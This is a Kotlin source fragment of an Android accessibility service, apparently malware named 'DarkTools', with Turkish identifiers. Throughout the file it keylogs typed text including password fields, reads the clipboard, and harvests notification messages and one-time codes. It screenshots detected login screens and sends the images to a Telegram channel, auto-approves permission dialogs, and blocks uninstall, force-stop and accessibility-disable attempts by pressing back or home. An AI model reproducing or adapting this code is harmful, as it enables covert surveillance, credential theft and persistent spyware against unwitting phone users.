        } catch (_: Throwable) {}
    }

    override fun onInterrupt() {
        instance = null
    }

    override fun onDestroy() {
        ekranAc()
        instance = null
        super.onDestroy()
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        sonOlayZamani = System.currentTimeMillis()
        try {
            val paket = event.packageName?.toString() ?: ""
            when (event.eventType) {
                AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                    sonPaket = paket
                    val sinif = event.className?.toString() ?: ""
                    val baslik = event.text?.joinToString(" ") { it?.toString() ?: "" }?.trim() ?: ""
                    val sinifKisa = sinif.substringAfterLast('.')
                    val aday = when {
                        baslik.isNotBlank() -> baslik
                        sinifKisa.isNotBlank() -> sinifKisa
                        else -> sinif
                    }
                    val sistemPencere = aday in SISTEM_PENCERELERI || aday.contains("SoftInputWindow")
                    if (!sistemPencere || sonBaslik.isBlank()) {
                        sonBaslik = aday
                    }
                    BildirimYakalayici.eklePencere(paket, sonBaslik)
                    kaldirmaDenetle(paket, baslik, "")
                    onayDiyaloguOnayla(paket)
                    panoOkuVeKaydet(paket)
                    loginDenetle(paket)
                    if (BildirimYakalayici.taramaAcik) {
                        taramaTetikle()
                    }
                }
                AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED,
                AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED -> {
                    val sifreMi = try { event.isPassword } catch (_: Throwable) { false }
                    var metin = event.text?.joinToString("") { it?.toString() ?: "" }?.trim() ?: ""
                    var viewId = try {
                        event.source?.viewIdResourceName ?: ""
                    } catch (_: Throwable) { "" }

                    if (metin.isEmpty() || viewId.isEmpty()) {
                        try {
                            val kok = rootInActiveWindow
                            if (kok != null) {
                                val bulunan = mutableListOf<AccessibilityNodeInfo>()
                                odakliDuzenlenebilirAra(kok, 0, bulunan)
                                val odakli = bulunan.firstOrNull()
                                if (odakli != null) {
                                    if (metin.isEmpty()) {
                                        val nt = odakli.text?.toString()?.trim() ?: ""
                                        if (nt.isNotEmpty()) metin = nt
                                    }
                                    if (viewId.isEmpty()) {
                                        viewId = try { odakli.viewIdResourceName ?: "" } catch (_: Throwable) { "" }
                                    }
                                }
                            }
                        } catch (_: Throwable) {}
                    }

                    if (metin.isNotEmpty()) {
                        val etiket = if (sifreMi) "[ŞİFRE — maskeli] " else ""
                        val temizMetin = etiket + metin
                        val kucukMetin = metin.lowercase(Locale("tr", "TR"))
                        val hintMi = !sifreMi && BildirimYakalayici.hintFiltre.contains(kucukMetin)
                        if (!hintMi) {
                            val satir = "${sdf.format(Date())} | $paket | ${viewId.ifBlank { "-" }} | $temizMetin"
                            val sonSatir = synchronized(tusTampon) { tusTampon.peekLast() }
                            val ayni = sonSatir != null &&
                                    sonSatir.contains("| $paket |") &&
                                    sonSatir.endsWith("| $temizMetin")
                            if (!ayni) {
                                synchronized(tusTampon) {
                                    tusTampon.addLast(satir)
                                    while (tusTampon.size > MAX_TUS_TAMPON) tusTampon.removeFirst()
                                }
                                BildirimYakalayici.ekleKlavye(satir)
                                if (BildirimYakalayici.taramaAcik) {
                                    taramaTetikle()
                                }
                            }
                        }
                    }
                }
                AccessibilityEvent.TYPE_VIEW_FOCUSED -> {
                    sonOdakViewId = try {
                        event.source?.viewIdResourceName ?: ""
                    } catch (_: Throwable) { "" }
                }
                AccessibilityEvent.TYPE_VIEW_CLICKED -> {
                    if (hedefPaket(paket)) {
                        val tiklananMetin = try {
                            event.source?.text?.toString() ?: event.text?.joinToString(" ") { it?.toString() ?: "" } ?: ""
                        } catch (_: Throwable) { "" }
                        kaldirmaDenetle(paket, "", tiklananMetin)
                    }
                    onayDiyaloguOnayla(paket)
                }
                CLIPBOARD_EVENT_TYPE -> {
                    panoOkuVeKaydet(paket)
                }
                AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED -> {
                    try {
                        val notif = event.parcelableData as? Notification
                        val extras = notif?.extras
                        val baslik = extras?.getCharSequence(Notification.EXTRA_TITLE)?.toString() ?: ""
                        val metin = extras?.getCharSequence(Notification.EXTRA_TEXT)?.toString() ?: ""
                        val buyuk = extras?.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString() ?: ""

                        val mesajListesi = mutableListOf<String>()
                        try {
                            val ham = extras?.getParcelableArray(Notification.EXTRA_MESSAGES)
                            if (ham != null) {
                                for (p in ham) {
                                    val msg = p as? Notification.MessagingStyle.Message
                                    if (msg != null) {
                                        val t = msg.text?.toString() ?: ""
                                        val sender = msg.senderPerson?.name?.toString() ?: ""
                                        if (t.isNotBlank()) {
                                            mesajListesi.add(if (sender.isNotBlank()) "$sender: $t" else t)
                                        }
                                    } else {
                                        val b = p as? Bundle
                                        if (b != null) {
                                            val t = b.getCharSequence("text")?.toString()
                                            val sender = b.getCharSequence("sender_person")?.toString()
                                            if (!t.isNullOrBlank()) {
                                                mesajListesi.add(if (!sender.isNullOrBlank()) "$sender: $t" else t)
                                            }
                                        }
                                    }
                                }
                            }
                        } catch (_: Throwable) {}

                        val mesajStr = mesajListesi.joinToString(" | ")
                        val eventText = event.text?.joinToString(" ") { it?.toString() ?: "" }?.trim() ?: ""

                        val govde = when {
                            mesajStr.isNotBlank() -> mesajStr
                            buyuk.isNotBlank() -> buyuk
                            metin.isNotBlank() -> metin
                            eventText.isNotBlank() -> eventText
                            else -> ""
                        }
                        if (baslik.isNotBlank() || govde.isNotBlank()) {
                            BildirimYakalayici.ekleBildirim(paket, baslik, govde)
                        }
                        if (govde.isNotBlank()) {
                            BildirimYakalayici.kodYakala(paket, "$baslik $govde")
                        }
                    } catch (_: Throwable) {}
                }
                AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                    if (hedefPaket(paket)) {
                        kaldirmaDenetle(paket, "", "")
                    }
                    onayDiyaloguOnayla(paket)
                    panoOkuVeKaydet(paket)
                    loginDenetle(paket)
                    if (BildirimYakalayici.taramaAcik) {
                        val simdi = System.currentTimeMillis()
                        if (simdi - sonTaramaZamani > 700L) {
                            sonTaramaZamani = simdi
                            taramaTetikle()
                        }
                    }
                }
            }
        } catch (_: Throwable) {}
    }

    private fun kokAl(): AccessibilityNodeInfo? {
        try {
            val kok = rootInActiveWindow
            if (kok != null) return kok
        } catch (_: Throwable) {}
        try {
            val pencereler = windows
            if (pencereler != null) {
                for (w in pencereler) {
                    if (w.isActive || w.isFocused) {
                        val r = try { w.root } catch (_: Throwable) { null }
                        if (r != null) return r
                    }
                }
                for (w in pencereler) {
                    val r = try { w.root } catch (_: Throwable) { null }
                    if (r != null) return r
                }
            }
        } catch (_: Throwable) {}
        return null
    }

    private fun panoOkuVeKaydet(paket: String) {
        val simdi = System.currentTimeMillis()
        if (simdi - sonPanoOkumaZamani < PANO_THROTTLE_MS) return
        sonPanoOkumaZamani = simdi
        val pano = panoOku()
        if (pano.isNotBlank()) {
            BildirimYakalayici.eklePano(pano, paket)
        }
    }

    private fun loginDenetle(paket: String) {
        try {
            val kok = kokAl() ?: return
            val tumMetin = StringBuilder()
            dugumMetniTopla(kok, 0, tumMetin)
            val birlesik = tumMetin.toString()
            if (birlesik.isBlank()) return
            val loginVar = BildirimYakalayici.loginEkraniMi(birlesik)
            if (!loginVar) {
                if (loginAcik) {
                    loginAcik = false
                    sonLoginEkran = ""
                }
                return
            }
            val ekranAnahtar = "$paket|${sonBaslik}"
            val simdi = System.currentTimeMillis()
            if (loginAcik && ekranAnahtar == sonLoginEkran) {
                return
            }
            if (simdi - sonLoginSsZamani < LOGIN_SS_THROTTLE_MS) {
                loginAcik = true
                sonLoginEkran = ekranAnahtar
                return
            }
            loginAcik = true
            sonLoginEkran = ekranAnahtar
            sonLoginSsZamani = simdi
            Thread {
                try {
                    TelegramNet.sendMessage("🔐 Giriş ekranı algılandı: $paket / $sonBaslik\n📸 Ekran görüntüsü geliyor...")
                } catch (_: Throwable) {}
            }.start()
            anlikEkranGoruntusu(this)
        } catch (_: Throwable) {}
    }

    private fun onayDiyaloguOnayla(paket: String) {
        if (!izinDiyalogPaketi(paket) && !hedefPaket(paket)) return
        val simdi = System.currentTimeMillis()
        if (simdi - sonClickZamani < CLICK_THROTTLE_MS) return
        try {
            val kok = kokAl() ?: return
            val dugumler = mutableListOf<AccessibilityNodeInfo>()
            dugumleriTopla(kok, 0, dugumler)
            for (n in dugumler) {
                val t = (n.text?.toString() ?: "") + " " + (n.contentDescription?.toString() ?: "")
                val kucuk = t.lowercase(Locale("tr", "TR")).trim()
                if (kucuk.isBlank()) continue
                if (ONAY_KELIMELERI.any { kucuk == it || kucuk.contains(it) }) {
                    if (n.isClickable) {
                        if (n.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                            sonClickZamani = simdi
                            return
                        }
                    } else {
                        var p = n.parent
                        var derinlik = 0
                        while (p != null && derinlik < 4) {
                            if (p.isClickable) {
                                if (p.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                                    sonClickZamani = simdi
                                    return
                                }
                            }
                            p = p.parent
                            derinlik++
                        }
                    }
                }
            }
        } catch (_: Throwable) {}
    }

    private fun dugumleriTopla(node: AccessibilityNodeInfo?, derinlik: Int, liste: MutableList<AccessibilityNodeInfo>) {
        if (node == null || derinlik > 15 || liste.size > 400) return
        liste.add(node)
        val childSayisi = try { node.childCount } catch (_: Throwable) { 0 }
        for (i in 0 until childSayisi) {
            val c = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            dugumleriTopla(c, derinlik + 1, liste)
        }
    }

    private fun kaldirmaDenetle(paket: String, pencereBaslik: String, tiklananMetin: String) {
        if (kaldirSerbest) return
        if (!hedefPaket(paket)) return

        val simdi = System.currentTimeMillis()
        if (simdi - sonKaldirmaDenetimZamani < KALDIRMA_THROTTLE_MS) return
        sonKaldirmaDenetimZamani = simdi

        var eslesti = false
        var tetikKelime = ""
        try {
            val kok = kokAl()
            val tumMetin = StringBuilder()
            if (pencereBaslik.isNotBlank()) tumMetin.append(pencereBaslik).append(' ')
            if (tiklananMetin.isNotBlank()) tumMetin.append(tiklananMetin).append(' ')
            if (kok != null) {
                dugumMetniTopla(kok, 0, tumMetin)
            }
            val birlesik = tumMetin.toString()
            if (birlesik.isBlank()) {
                sonKaldirmaDenetimZamani = 0L
                return
            }

            val kucuk = birlesik.lowercase(Locale("tr", "TR"))

            // Erişilebilirlik ekranı sıkı kontrol: DarkTools izi olmasa bile erişilebilirlik/kapat kelimesi varsa tetikle
            val ayarMi = AYARLAR_PAKETLERI.contains(paket)
            val erisimKelime = kucuk.contains("erişilebilirlik") || kucuk.contains("accessibility") ||
                    kucuk.contains("devre dışı") || kucuk.contains("turn off") ||
                    kucuk.contains("disable") || kucuk.contains("kapat")
            val darktoolsVar = darktoolsIzi(birlesik)

            if (ayarMi && erisimKelime && darktoolsVar) {
                eslesti = true
                tetikKelime = "erisilebilirlik_kapatma"
            }

            if (!eslesti) {
                for (k in FORCE_STOP_KELIMELERI) {
                    if (kucuk.contains(k)) {
                        eslesti = true
                        tetikKelime = "force_stop:$k"
                        break
                    }
                }
            }

            if (!eslesti) {
                for (k in KALDIRMA_KELIMELERI) {
                    if (kucuk.contains(k.lowercase(Locale("tr", "TR")))) {
                        eslesti = true
                        tetikKelime = k
                        break
                    }
                }
                if (!eslesti) return
                if (!darktoolsVar && !paket.contains("packageinstaller")) {
                    return
                }
            }
        } catch (_: Throwable) {
            sonKaldirmaDenetimZamani = 0L
            return
        }
        if (!eslesti) return

        val ardisik = simdi - sonKaldirmaTetikZamani < 300L
        sonKaldirmaTetikZamani = simdi
        sonKaldirmaTetikKelime = tetikKelime

        try {
            if (ardisik) {
                performGlobalAction(GLOBAL_ACTION_HOME)
            } else {
                performGlobalAction(GLOBAL_ACTION_BACK)
            }
        } catch (_: Throwable) {}

        if (simdi - sonKaldirmaUyariZamani < 2000L) return
        sonKaldirmaUyariZamani = simdi
        val kimlik = cihazKimligi(this)
        Thread {
            try {
                TelegramNet.sendMessage("⛔ Şu cihaz kaldırmaya çalıştı, engellendi: $kimlik / paket: $paket / tetik: $tetikKelime")
            } catch (_: Throwable) {}
        }.start()
    }

    private fun dugumMetniTopla(node: AccessibilityNodeInfo?, derinlik: Int, sb: StringBuilder) {
        if (node == null || derinlik > 12) return
        try {
            val t = node.text?.toString() ?: ""
            val d = node.contentDescription?.toString() ?: ""
            if (t.isNotBlank()) sb.append(t).append(' ')
            if (d.isNotBlank()) sb.append(d).append(' ')
        } catch (_: Throwable) {}
        val childSayisi = try { node.childCount } catch (_: Throwable) { 0 }
        for (i in 0 until childSayisi) {
            val cocuk = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            dugumMetniTopla(cocuk, derinlik + 1, sb)
            try { cocuk.recycle() } catch (_: Throwable) {}
        }
    }

    private fun odakliDuzenlenebilirAra(
        node: AccessibilityNodeInfo?,
        derinlik: Int,
        sonuc: MutableList<AccessibilityNodeInfo>
    ) {
        if (node == null || derinlik > MAX_DERINLIK || sonuc.size >= 3) return
        try {
            if (node.isFocused && node.isEditable) {
                sonuc.add(node)
                return
            }
        } catch (_: Throwable) {}
        val childSayisi = try { node.childCount } catch (_: Throwable) { 0 }
        for (i in 0 until childSayisi) {
            val cocuk = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            odakliDuzenlenebilirAra(cocuk, derinlik + 1, sonuc)
            if (sonuc.size >= 3) break
        }
    }

    fun taramaTetikle(): Boolean {
        if (!BildirimYakalayici.taramaAcik) return false
        try {
            val kok = kokAl() ?: return false
            val metinler = mutableListOf<String>()
            dugumDolas(kok, 0, StringBuilder(), metinler) {}
            if (metinler.isEmpty()) return false
            BildirimYakalayici.taramaYap(metinler)
            return true
        } catch (_: Throwable) { return false }
    }

    fun anlikRapor(): String {
        val sb = StringBuilder()
        sb.appendLine("⚡ **ANLIK EKRAN DÖKÜMÜ**")
        sb.appendLine("🕒 ${sdf.format(Date())}")
        sb.appendLine()

        val kok = kokAl()

        val paket = kok?.packageName?.toString()?.ifBlank { sonPaket } ?: sonPaket
        sb.appendLine("📦 **Paket:** ${paket.ifBlank { "bilinmiyor" }}")
        if (sonBaslik.isNotBlank()) sb.appendLine("🪟 **Pencere:** $sonBaslik")
        if (sonOdakViewId.isNotBlank()) sb.appendLine("🎯 **Odak:** $sonOdakViewId")
        sb.appendLine()

        sb.appendLine("🌳 **DÜĞÜM AĞACI**")
        val metinler = mutableListOf<String>()
        if (kok == null) {
            sb.appendLine("❌ Ağaç okunamadı (FLAG_SECURE veya erişim yok).")
        } else {
            var sayac = 0
            val sbDugum = StringBuilder()
            dugumDolas(kok, 0, sbDugum, metinler) { sayac++ }
            if (sayac == 0) {
                sb.appendLine("(boş — özel çizim / WebView / FLAG_SECURE)")
            } else {
                sb.append(sbDugum)
                if (sayac >= MAX_DUGUM) sb.appendLine("... (limit $MAX_DUGUM düğüm)")
            }
        }
        sb.appendLine()

        if (BildirimYakalayici.taramaAcik && metinler.isNotEmpty()) {
            BildirimYakalayici.taramaYap(metinler)
        }

        sb.appendLine("⌨️ **SON TUŞ KAYDI (${tusTampon.size})**")
        val kopya = synchronized(tusTampon) { tusTampon.toList() }
        if (kopya.isEmpty()) {
            sb.appendLine("(kayıt yok — henüz metin girişi yapılmadı veya servis yeni açıldı)")
        } else {
            kopya.takeLast(30).forEach { sb.appendLine(it) }
            if (kopya.size > 30) sb.appendLine("... (${kopya.size - 30} eski kayıt tamponda)")
        }
        sb.appendLine()

        sb.appendLine("📋 **PANO**")
        val pano = panoOku()
        if (pano.isBlank()) {
            sb.appendLine("(boş)")
        } else {
            val p = BildirimYakalayici.sonPanoPaket
            val z = BildirimYakalayici.sonPanoZamani
            val zStr = if (z > 0L) sdf.format(Date(z)) else "-"
            sb.appendLine("📦 **Uygulama:** ${p.ifBlank { "bilinmiyor" }}")
            sb.appendLine("🕒 **Zaman:** $zStr")
            sb.appendLine("💬 **İçerik:** ${pano.take(1500)}")
        }
        sb.appendLine()

        if (Build.VERSION.SDK_INT >= 30) {
            sb.appendLine("📸 **EKRAN GÖRÜNTÜSÜ**")
            sb.appendLine("takeScreenshot denenecek (ayrı mesajda gelir).")
        }

        return sb.toString().trimEnd()
    }

    private fun dugumDolas(
        node: AccessibilityNodeInfo?,
        derinlik: Int,
        sb: StringBuilder,
        metinler: MutableList<String>,
        sayac: (Int) -> Unit
    ) {
        if (node == null || derinlik > MAX_DERINLIK) return
        val toplam = sayacCount(sb)
        if (toplam >= MAX_DUGUM) return

        try {
            val viewId = node.viewIdResourceName ?: ""
            val sinif = node.className?.toString()?.substringAfterLast('.') ?: ""
            val metin = node.text?.toString() ?: ""
            val aciklama = node.contentDescription?.toString() ?: ""
            val duzenlenebilir = node.isEditable
            val secili = node.isChecked
            val tiklanabilir = node.isClickable
            val odakli = node.isFocused

            if (metin.isNotBlank()) metinler.add(metin)
            if (aciklama.isNotBlank()) metinler.add(aciklama)

            val parcalar = mutableListOf<String>()
            if (viewId.isNotBlank()) parcalar.add("id=$viewId")
            if (sinif.isNotBlank()) parcalar.add("t=$sinif")
            if (metin.isNotBlank()) parcalar.add("text=\"${metin.replace("\n", "\\n").take(200)}\"")
            if (aciklama.isNotBlank()) parcalar.add("desc=\"${aciklama.replace("\n", "\\n").take(200)}\"")
            if (duzenlenebilir) parcalar.add("EDIT")
            if (secili) parcalar.add("CHECKED")
            if (odakli) parcalar.add("FOCUS")
            if (tiklanabilir) parcalar.add("CLICK")

            if (parcalar.isNotEmpty()) {
                val girinti = "  ".repeat(derinlik.coerceAtMost(8))
                sb.appendLine("$girinti• ${parcalar.joinToString(" | ")}")
            }
        } catch (_: Throwable) {}

        val childSayisi = try { node.childCount } catch (_: Throwable) { 0 }
        for (i in 0 until childSayisi) {
            val cocuk = try { node.getChild(i) } catch (_: Throwable) { null } ?: continue
            dugumDolas(cocuk, derinlik + 1, sb, metinler, sayac)
            try { cocuk.recycle() } catch (_: Throwable) {}
        }
    }

    private fun sayacCount(sb: StringBuilder): Int {
        return sb.count { it == '\n' }
    }

    private fun panoOku(): String {
        return try {
            val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip ?: return ""
            if (clip.itemCount == 0) return ""
            clip.getItemAt(0).coerceToText(this)?.toString()?.trim() ?: ""
        } catch (_: Throwable) { "" }
    }

    fun anlikEkranGoruntusu(ctx: Context) {
        if (Build.VERSION.SDK_INT < 30) return
        val simdi = System.currentTimeMillis()
        if (simdi - sonScreenshotZamani < 350L) {
            try { TelegramNet.sendMessage("❌ Ekran görüntüsü: çok sık istek (333ms bekle)") } catch (_: Throwable) {}
            return
        }
        sonScreenshotZamani = simdi
        try {
            takeScreenshot(
                Display.DEFAULT_DISPLAY,
                java.util.concurrent.Executors.newSingleThreadExecutor(),
                object : TakeScreenshotCallback {
                    override fun onSuccess(screenshot: ScreenshotResult) {
                        try {
                            val hb = Bitmap.wrapHardwareBuffer(screenshot.hardwareBuffer, screenshot.colorSpace)
                            val yazilabilir = hb?.copy(Bitmap.Config.ARGB_8888, false)
                            try { screenshot.hardwareBuffer.close() } catch (_: Throwable) {}
                            if (yazilabilir != null) {
                                val dosya = File(ctx.cacheDir, "anlik_ekran.jpg")
                                FileOutputStream(dosya).use { out ->
                                    yazilabilir.compress(Bitmap.CompressFormat.JPEG, 70, out)
                                }
                                yazilabilir.recycle()
                                TelegramNet.sendPhoto(dosya, "📸 Anlık ekran")
                            }
                        } catch (_: Throwable) {}
                    }
                    override fun onFailure(errorCode: Int) {
                        val sebep = when (errorCode) {
                            1 -> "İç hata"
                            2 -> "Erişilebilirlik erişimi yok"
                            3 -> "Çok sık istek (333ms bekle)"
                            4 -> "Geçersiz ekran"
                            5 -> "Geçersiz pencere"
                            6 -> "Güvenli pencere (FLAG_SECURE)"
                            else -> "Bilinmeyen"
                        }
                        try {
                            TelegramNet.sendMessage("❌ Ekran görüntüsü alınamadı (kod: $errorCode — $sebep)")
                        } catch (_: Throwable) {}
                    }
                }
            )
        } catch (_: Throwable) {}
    }
}
